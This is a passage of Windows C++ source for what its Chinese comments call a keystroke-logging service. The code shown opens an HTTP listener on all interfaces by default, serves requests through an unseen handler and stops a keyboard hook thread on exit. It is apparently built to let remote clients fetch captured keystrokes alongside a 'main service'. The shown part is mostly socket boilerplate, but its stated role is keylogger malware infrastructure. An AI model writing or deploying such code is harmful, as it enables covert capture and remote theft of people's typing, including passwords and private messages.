    SOCKET listenSock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) {
        WSACleanup();
        return 1;
    }

    // 端口复用 (避免 TIME_WAIT 导致 bind 失败)
    BOOL reuse = TRUE;
    setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (char*)&reuse, sizeof(reuse));

    // ---- 绑定地址 ----
    sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons((u_short)g_cfg.listenPort);

    if (wcscmp(g_cfg.bindIP, L"0.0.0.0") == 0) {
        addr.sin_addr.s_addr = htonl(INADDR_ANY);
    } else {
        char ipA[64] = {0};
        WideCharToMultiByte(CP_ACP, 0, g_cfg.bindIP, -1, ipA, 64, nullptr, nullptr);
        if (inet_pton(AF_INET, ipA, &addr.sin_addr) <= 0) {
            addr.sin_addr.s_addr = htonl(INADDR_ANY);
        }
    }

    if (bind(listenSock, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(listenSock);
        WSACleanup();
        return 1;
    }

    if (listen(listenSock, SOMAXCONN) == SOCKET_ERROR) {
        closesocket(listenSock);
        WSACleanup();
        return 1;
    }

    // ---- 主循环: select 轮询接受连接, 每~4s复查主服务, 主服务退出则本服务优雅退出 ----
    int mainCheckTick = 0;
    bool shouldExit = false;
    while (!shouldExit) {
        fd_set rfds;
        FD_ZERO(&rfds);
        FD_SET(listenSock, &rfds);
        TIMEVAL tv;
        tv.tv_sec = 0;
        tv.tv_usec = 500000;   // 500ms
        int sel = select(0, &rfds, NULL, NULL, &tv);
        if (sel == 0) {
            if (++mainCheckTick >= 8) {
                mainCheckTick = 0;
                if (!IsMainServiceRunning()) {
                    shouldExit = true;   // 主服务已退出 -> 键盘记录服务同步退出
                }
            }
            continue;
        }
        if (sel == SOCKET_ERROR) continue;

        sockaddr_in clientAddr;
        memset(&clientAddr, 0, sizeof(clientAddr));
        int clientLen = sizeof(clientAddr);
        SOCKET clientSock = accept(listenSock, (sockaddr*)&clientAddr, &clientLen);
        if (clientSock == INVALID_SOCKET) continue;

        // 接收超时 5 秒, 防止慢客户端阻塞
        DWORD timeout = 5000;
        setsockopt(clientSock, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));

        // 接收完整 HTTP 请求
        std::string requestData;
        char buffer[4096];
        bool requestComplete = false;
        while (true) {
            int bytesRecv = recv(clientSock, buffer, sizeof(buffer) - 1, 0);
            if (bytesRecv <= 0) break;
            buffer[bytesRecv] = '\0';
            requestData += buffer;
            if (requestData.size() > MAX_HTTP_REQ_SIZE) break;

            size_t headerEnd = requestData.find("\r\n\r\n");
            if (headerEnd == std::string::npos) continue;

            size_t clPos = CaseInsensitiveFind(requestData, "Content-Length:");
            if (clPos != std::string::npos) {
                size_t valStart = clPos + 15;
                while (valStart < requestData.size() &&
                       (requestData[valStart] == ' ' || requestData[valStart] == '\t'))
                    valStart++;
                uint64_t contentLen = 0;
                bool clValid = true;
                for (size_t i = valStart; i < requestData.size(); ++i) {
                    if (requestData[i] >= '0' && requestData[i] <= '9') {
                        contentLen = contentLen * 10 + (uint64_t)(requestData[i] - '0');
                        if (contentLen > MAX_HTTP_REQ_SIZE) { clValid = false; break; }
                    } else {
                        break;
                    }
                }
                if (!clValid) break;
                size_t bodyStart = headerEnd + 4;
                if (requestData.size() - bodyStart < contentLen) continue;
            }
            requestComplete = true;
            break;
        }

        if (requestComplete && !requestData.empty()) {
            std::string response = HandleRequest(requestData);
            TcpSendAll(clientSock, response.c_str(), (int)response.size());
        }

        shutdown(clientSock, SD_BOTH);
        closesocket(clientSock);
    }

    // ---- 清理: 移除钩子线程 -> 关闭 socket ----
    if (hHookThread) {
        // 通过向钩子线程投递 WM_QUIT 结束消息泵, 让钩子优雅卸载
        PostThreadMessage(GetThreadId(hHookThread), WM_QUIT, 0, 0);
        WaitForSingleObject(hHookThread, 2000);
        CloseHandle(hHookThread);
    }
    closesocket(listenSock);
    WSACleanup();
    return 0;
}
